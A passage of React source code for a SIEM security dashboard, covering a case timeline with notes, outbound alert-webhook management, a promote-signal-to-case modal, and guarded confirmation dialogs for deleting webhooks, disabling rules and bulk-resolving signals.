                            <TimelineConnector />
                            <TimelineTime title={formatNsTimestamp(caseDetail.case.created_at)}>
                              {formatNsTimestamp(caseDetail.case.created_at).slice(0, 19)} UTC
                            </TimelineTime>
                            <TimelineTitle>
                              Case opened · {caseDetail.case.assignee || 'unassigned'}
                            </TimelineTitle>
                            <TimelineDescription>
                              {(() => {
                                const sigCount = (caseDetail.case.signal_ids ?? []).length;
                                const trCount = (caseDetail.case.trace_ids ?? []).length;
                                return `Severity ${caseDetail.case.severity}, ${sigCount} ${sigCount === 1 ? 'signal' : 'signals'}, ${trCount} ${trCount === 1 ? 'trace' : 'traces'}`;
                              })()}
                            </TimelineDescription>
                          </TimelineItem>
                          {caseDetail.comments.map((cmt) => (
                            <TimelineItem
                              key={cmt.id}
                              value={cmt.id}
                              status="complete"
                            >
                              <TimelineMarker />
                              <TimelineConnector />
                              <TimelineTime title={formatNsTimestamp(cmt.created_at)}>
                                {formatNsTimestamp(cmt.created_at).slice(0, 19)} UTC
                              </TimelineTime>
                              <TimelineTitle>{cmt.author}</TimelineTitle>
                              <TimelineDescription>{cmt.body}</TimelineDescription>
                            </TimelineItem>
                          ))}
                        </Timeline>

                        <form onSubmit={handleAddComment} style={{ display: 'flex', gap: 8, flexWrap: 'wrap' }}>
                          <label htmlFor="sbx-case-note-input" className="sr-only">
                            Add case note
                          </label>
                          <input
                            id="sbx-case-note-input"
                            aria-label="Add case note"
                            className="sbx-input"
                            style={{ flex: '1 1 180px' }}
                            placeholder={isDemo ? 'Sign in as admin to add case notes' : 'Add case note...'}
                            disabled={isDemo}
                            value={commentText}
                            onChange={(e) => setCommentText(e.target.value)}
                          />
                          <button
                            type="submit"
                            className="sbx-btn sbx-btn-primary"
                            disabled={isDemo || !commentText.trim()}
                            title={isDemo ? 'Read-only demo: sign in as admin to add case notes' : undefined}
                          >
                            Add case note
                          </button>
                        </form>
                      </div>
                    </div>
                  )}
                </div>
              </ResizablePanel>
            </Resizable>
          )}
        </TabsPanel>

        {/* 6. ALERT WEBHOOKS */}
        <TabsPanel value="webhooks">
          {tab === 'webhooks' && (
            <div
              key="webhooks"
              className="sbx-panel sbx-tab-stage"
              data-instant={tabInstant ? 'true' : 'false'}
            >
              <div className="sbx-panel-header">
                <span className="sbx-panel-title">Outbound alert webhooks</span>
                <div style={{ display: 'flex', alignItems: 'center', gap: 8, flexWrap: 'wrap' }}>
                  {onOpenSettings && (
                    <button
                      type="button"
                      className="sbx-btn sbx-btn-xs"
                      onClick={() => onOpenSettings('alerts')}
                    >
                      Open in Settings
                    </button>
                  )}
                </div>
              </div>

              <div className="sbx-panel-body" style={{ display: 'grid', gap: 14 }}>
                {webhooksForbidden ? (
                  <div
                    data-testid="siem-webhooks-readonly-lock"
                    className="sbx-readonly-notice"
                  >
                    <strong>Admin access required.</strong> Alert webhook destinations and bearer URLs
                    are restricted to authenticated admin sessions.
                  </div>
                ) : (
                  <>
                    {whError && <div className="sbx-toast" role="alert">{whError}</div>}

                    <div className="sbx-table-wrap sbx-table-scroll-sm">
                      <table className="sbx-table sbx-table-compact" style={{ minWidth: 880 }}>
                        <colgroup>
                          <col style={{ width: 132 }} />
                          <col style={{ width: 88 }} />
                          <col />
                          <col style={{ width: 82 }} />
                          <col style={{ width: 144 }} />
                          <col style={{ width: 108 }} />
                          <col style={{ width: 198 }} />
                        </colgroup>
                        <thead>
                          <tr>
                            <th>Name</th>
                            <th>Provider</th>
                            <th>Masked URL</th>
                            <th>Severity</th>
                            <th>Events</th>
                            <th>Last Delivery</th>
                            <th />
                          </tr>
                        </thead>
                        <tbody>
                          {webhooksLoading && webhooks === null ? (
                            <tr>
                              <td colSpan={7}>
                                <ListSkeleton rows={3} />
                              </td>
                            </tr>
                          ) : (webhooks ?? []).length === 0 ? (
                            <tr>
                              <td
                                colSpan={7}
                                style={{ textAlign: 'center', color: 'var(--text-muted)', padding: 18 }}
                              >
                                No outbound alert webhooks configured yet.
                              </td>
                            </tr>
                          ) : (
                            (webhooks ?? []).map((hook) => (
                              <tr key={hook.id}>
                                <td style={{ fontWeight: 500 }}>
                                  <HoverCard>
                                    <HoverCardTrigger
                                      render={
                                        <button
                                          type="button"
                                          className="sbx-m3a-title-btn"
                                          aria-label={`Webhook details for ${hook.name}`}
                                        />
                                      }
                                    >
                                      {hook.name}
                                    </HoverCardTrigger>
                                    <HoverCardContent side="bottom" align="start">
                                      <HoverCardArrow />
                                      <div className="sbx-ui-card-meta">
                                        <div className="sbx-ui-card-title">{hook.name}</div>
                                        <div className="sbx-m3a-kv-grid">
                                          <span className="sbx-m3a-kv-key">Provider</span>
                                          <span className="sbx-m3a-kv-val">{hook.provider}</span>
                                          <span className="sbx-m3a-kv-key">Signing</span>
                                          <span className="sbx-m3a-kv-val">
                                            {hook.has_secret ? 'HMAC-SHA256 configured' : 'Unsigned'}
                                          </span>
                                          <span className="sbx-m3a-kv-key">Last Status</span>
                                          <span className="sbx-m3a-kv-val">
                                            {hook.last_status_code ? `HTTP ${hook.last_status_code}` : 'Never sent'}
                                          </span>
                                        </div>
                                      </div>
                                    </HoverCardContent>
                                  </HoverCard>
                                </td>
                                <td>
                                  <span className="sbx-badge sbx-badge-low mono">
                                    {hook.provider.toUpperCase()}
                                  </span>
                                </td>
                                <td className="mono" style={{ fontSize: 11.5 }}>
                                  <ExpandableSegment>{hook.url}</ExpandableSegment>
                                </td>
                                <td>
                                  <span className={`sbx-badge sbx-badge-${severityRank(hook.min_severity)}`}>
                                    {hook.min_severity.toUpperCase()}
                                  </span>
                                </td>
                                <td className="mono" style={{ fontSize: 11, color: 'var(--text-secondary)' }}>
                                  <ExpandableSegment>{(hook.events ?? []).join(', ')}</ExpandableSegment>
                                </td>
                                <td className="mono" style={{ fontSize: 11 }}>
                                  {whTestResult[hook.id] ? (
                                    <span
                                      style={{
                                        color: whTestResult[hook.id].ok
                                          ? 'var(--sev-ok)'
                                          : 'var(--sev-critical-text)',
                                      }}
                                    >
                                      {whTestResult[hook.id].text}
                                    </span>
                                  ) : hook.last_status_code ? (
                                    <span
                                      style={{
                                        color:
                                          hook.last_status_code >= 200 && hook.last_status_code < 300
                                            ? 'var(--sev-ok)'
                                            : 'var(--sev-critical-text)',
                                      }}
                                    >
                                      HTTP {hook.last_status_code}
                                    </span>
                                  ) : (
                                    <span style={{ color: 'var(--text-muted)' }}>Never sent</span>
                                  )}
                                </td>
                                <td>
                                  <div style={{ display: 'flex', gap: 6, justifyContent: 'flex-end' }}>
                                    <button
                                      type="button"
                                      className="sbx-btn sbx-btn-xs"
                                      disabled={whBusy}
                                      aria-label={`Send Test Sitrep to ${hook.name}`}
                                      onClick={() => void handleTestWebhook(hook.id)}
                                    >
                                      Send Test Sitrep
                                    </button>
                                    <button
                                      type="button"
                                      className="sbx-btn sbx-btn-danger sbx-btn-xs"
                                      disabled={whBusy}
                                      aria-label={`Delete webhook ${hook.name}`}
                                      onClick={() => setPendingDeleteWebhook(hook)}
                                    >
                                      <IconTrash size={11} /> Delete
                                    </button>
                                  </div>
                                </td>
                              </tr>
                            ))
                          )}
                        </tbody>
                      </table>
                    </div>

                    <form
                      onSubmit={(e) => void handleCreateWebhook(e)}
                      style={{
                        display: 'grid',
                        gridTemplateColumns: 'repeat(auto-fit, minmax(min(260px, 100%), 1fr))',
                        gap: 10,
                        borderTop: '1px solid var(--border-hairline)',
                        paddingTop: 12,
                      }}
                    >
                      <label style={{ display: 'grid', gap: 4 }}>
                        <span style={{ fontSize: 11.5, color: 'var(--text-secondary)' }}>Webhook name</span>
                        <input
                          aria-label="Webhook Name"
                          className="sbx-input"
                          required
                          placeholder="SOC Slack"
                          value={whName}
                          onChange={(e) => setWhName(e.target.value)}
                        />
                      </label>

                      <label style={{ display: 'grid', gap: 4 }}>
                        <span style={{ fontSize: 11.5, color: 'var(--text-secondary)' }}>Provider</span>
                        <Select
                          ariaLabel="Webhook Provider"
                          value={whProvider}
                          options={[
                            { value: 'slack', label: 'Slack (Block Kit)' },
                            { value: 'discord', label: 'Discord (Embed)' },
                            { value: 'pagerduty', label: 'PagerDuty (Events v2)' },
                            { value: 'generic', label: 'Generic (HMAC-SHA256)' },
                          ]}
                          onChange={(val) => setWhProvider(val as WebhookProvider)}
                        />
                      </label>

                      <label style={{ display: 'grid', gap: 4 }}>
                        <span style={{ fontSize: 11.5, color: 'var(--text-secondary)' }}>Destination URL</span>
                        <input
                          aria-label="Destination URL"
                          className="sbx-input mono"
                          required
                          placeholder="https://hooks.slack.com/services/..."
                          value={whUrl}
                          onChange={(e) => setWhUrl(e.target.value)}
                        />
                      </label>

                      <label style={{ display: 'grid', gap: 4 }}>
                        <span style={{ fontSize: 11.5, color: 'var(--text-secondary)' }}>
                          Min severity
                        </span>
                        <Select
                          ariaLabel="Webhook Min Severity"
                          value={whMinSev}
                          options={[
                            { value: 'critical', label: 'Critical' },
                            { value: 'high', label: 'High' },
                            { value: 'medium', label: 'Medium' },
                            { value: 'low', label: 'Low' },
                          ]}
                          onChange={setWhMinSev}
                        />
                      </label>

                      <label style={{ display: 'grid', gap: 4 }}>
                        <span style={{ fontSize: 11.5, color: 'var(--text-secondary)' }}>
                          Signing secret / routing key (optional)
                        </span>
                        <input
                          aria-label="Webhook Secret"
                          type="password"
                          className="sbx-input mono"
                          placeholder="HMAC secret or PagerDuty routing key"
                          value={whSecret}
                          onChange={(e) => setWhSecret(e.target.value)}
                        />
                      </label>

                      <div
                        style={{
                          gridColumn: '1 / -1',
                          display: 'flex',
                          alignItems: 'center',
                          justifyContent: 'space-between',
                          gap: 10,
                          flexWrap: 'wrap',
                        }}
                      >
                        <div style={{ display: 'flex', gap: 12, flexWrap: 'wrap', alignItems: 'center' }}>
                          {(
                            [
                              { id: 'attack_story', label: 'Attack stories' },
                              { id: 'behavioral_anomaly', label: 'Behavioral anomalies' },
                              { id: 'ci_gate_failed', label: 'CI gate failures' },
                              { id: 'signal', label: 'SIEM signals' },
                            ] as const
                          ).map((ev) => (
                            <label key={ev.id} className="sbx-checkbox-label">
                              <input
                                type="checkbox"
                                className="sbx-checkbox"
                                checked={whEvents.includes(ev.id)}
                                onChange={() => toggleWhEvent(ev.id)}
                              />
                              <span>{ev.label}</span>
                            </label>
                          ))}
                        </div>

                        <Button
                          type="submit"
                          className="sbx-btn sbx-btn-primary"
                          disabled={whBusy}
                          data-agent-confirm="Create alert webhook"
                          onClick={(_e, details) => {
                            webhookSourceRef.current = details.source;
                          }}
                        >
                          Add Webhook
                        </Button>
                      </div>
                    </form>
                  </>
                )}
              </div>
            </div>
          )}
        </TabsPanel>
      </Tabs>

      {/* Promote-to-Case Modal */}
      <Modal
        open={promoteSignals.length > 0}
        onClose={() => setPromoteSignals([])}
        ariaLabel="Promote Signal to Case"
        width="min(520px, 94vw)"
        container={typeof document !== 'undefined' ? document.body : undefined}
      >
        <div className="sbx-panel-header">
          <span className="sbx-panel-title">
            Promote {promoteSignals.length > 1 ? `${promoteSignals.length} signals` : 'signal'} to case
          </span>
          <button
            type="button"
            className="sbx-btn sbx-btn-xs"
            aria-label="Close dialog"
            onClick={() => setPromoteSignals([])}
          >
            <IconClose size={12} />
          </button>
        </div>
        <form
          onSubmit={handlePromoteSubmit}
          className="sbx-panel-body"
          style={{ display: 'grid', gap: 10 }}
        >
          <label style={{ display: 'grid', gap: 4 }}>
            <span style={{ fontSize: 11.5, color: 'var(--text-secondary)' }}>Case title</span>
            <input
              className="sbx-input"
              required
              value={caseTitle}
              onChange={(e) => setCaseTitle(e.target.value)}
            />
          </label>
          <label style={{ display: 'grid', gap: 4 }}>
            <span style={{ fontSize: 11.5, color: 'var(--text-secondary)' }}>Assignee</span>
            <input
              className="sbx-input mono"
              value={caseAssignee}
              onChange={(e) => setCaseAssignee(e.target.value)}
            />
          </label>
          <label style={{ display: 'grid', gap: 4 }}>
            <span style={{ fontSize: 11.5, color: 'var(--text-secondary)' }}>Description</span>
            <textarea
              className="sbx-textarea"
              rows={3}
              value={caseDesc}
              onChange={(e) => setCaseDesc(e.target.value)}
            />
          </label>
          <div style={{ display: 'flex', justifyContent: 'flex-end', gap: 8 }}>
            <button
              type="button"
              className="sbx-btn"
              onClick={() => setPromoteSignals([])}
            >
              Cancel
            </button>
            <button type="submit" className="sbx-btn sbx-btn-primary">
              Create Case
            </button>
          </div>
        </form>
      </Modal>

      {/* Guarded Webhook Deletion Confirmation */}
      <AlertDialog
        open={Boolean(pendingDeleteWebhook)}
        onOpenChange={(nextOpen, details) => {
          if (!nextOpen) {
            if (details.returnValue === 'confirm' && pendingDeleteWebhook) {
              const allowed = guardAgentChange(details, {
                isDemo: webhooksForbidden,
                requireConfirm: true,
                confirmed: true,
                label: `Delete webhook ${pendingDeleteWebhook.name}`,
              });
              if (allowed) {
                void handleDeleteWebhook(pendingDeleteWebhook.id);
              }
            }
            setPendingDeleteWebhook(null);
          }
        }}
      >
        <AlertDialogBackdrop />
        <AlertDialogContent>
          <AlertDialogTitle>Delete alert webhook</AlertDialogTitle>
          <AlertDialogDescription>
            Remove outbound alert webhook "{pendingDeleteWebhook?.name}"? Alerts will no longer be
            delivered to {pendingDeleteWebhook?.url}.
          </AlertDialogDescription>
          <div>
            <AlertDialogClose value="cancel">Cancel</AlertDialogClose>
            <AlertDialogClose
              value="confirm"
              data-agent-confirm={`Delete alert webhook ${pendingDeleteWebhook?.name ?? ''}`}
            >
              Delete Webhook
            </AlertDialogClose>
          </div>
        </AlertDialogContent>
      </AlertDialog>

      {/* Guarded Rule Disable Confirmation */}
      <AlertDialog
        open={Boolean(pendingDisableRule)}
        onOpenChange={(nextOpen, details) => {
          if (!nextOpen) {
            if (details.returnValue === 'confirm' && pendingDisableRule) {
              const allowed = guardAgentChange(details, {
                isDemo,
                requireConfirm: true,
                confirmed: true,
                label: `Disable rule ${pendingDisableRule.id}`,
              });
              if (allowed) {
                void handleSaveRule(false);
              }
            }
            setPendingDisableRule(null);
          }
        }}
      >
        <AlertDialogBackdrop />
        <AlertDialogContent>
          <AlertDialogTitle>Disable detection rule</AlertDialogTitle>
          <AlertDialogDescription>
            Disable "{pendingDisableRule?.title}" in the live SIEM correlation engine?
          </AlertDialogDescription>
          <div>
            <AlertDialogClose value="cancel">Cancel</AlertDialogClose>
            <AlertDialogClose
              value="confirm"
              data-agent-confirm={`Disable detection rule ${pendingDisableRule?.title ?? ''}`}
            >
              Disable Rule
            </AlertDialogClose>
          </div>
        </AlertDialogContent>
      </AlertDialog>

      {/* Guarded Bulk Signal Resolve / Suppress Confirmation */}
      <AlertDialog
        open={Boolean(pendingBulkSignalAction)}
        onOpenChange={(nextOpen, details) => {
          if (!nextOpen) {
            if (details.returnValue === 'confirm' && pendingBulkSignalAction) {
              const allowed = guardAgentChange(details, {
                isDemo,
                requireConfirm: true,
                confirmed: true,
                label: `Bulk ${pendingBulkSignalAction.action} ${pendingBulkSignalAction.ids.length} signals`,
              });
              if (allowed) {
                void handleBulkTriage(pendingBulkSignalAction.ids, 'benign', {
                  suppress: pendingBulkSignalAction.action === 'suppress',
                });
              }
            }
            setPendingBulkSignalAction(null);
          }
        }}
      >
        <AlertDialogBackdrop />
        <AlertDialogContent>
          <AlertDialogTitle>
            {pendingBulkSignalAction?.action === 'suppress'
              ? 'Suppress selected signals'
              : 'Resolve selected signals'}
          </AlertDialogTitle>
          <AlertDialogDescription>
            Mark {pendingBulkSignalAction?.ids.length ?? 0} selected signal
            {(pendingBulkSignalAction?.ids.length ?? 0) === 1 ? '' : 's'} as benign
            {pendingBulkSignalAction?.action === 'suppress'
              ? ' and hide them from the active queue'
              : ''}
            ?
          </AlertDialogDescription>
          <div>
            <AlertDialogClose value="cancel">Cancel</AlertDialogClose>
            <AlertDialogClose
              value="confirm"
              data-agent-confirm={`${
                pendingBulkSignalAction?.action === 'suppress' ? 'Suppress' : 'Resolve'
              } ${pendingBulkSignalAction?.ids.length ?? 0} signals`}
            >
              Confirm
            </AlertDialogClose>
          </div>
        </AlertDialogContent>
      </AlertDialog>
    </div>
  );
}
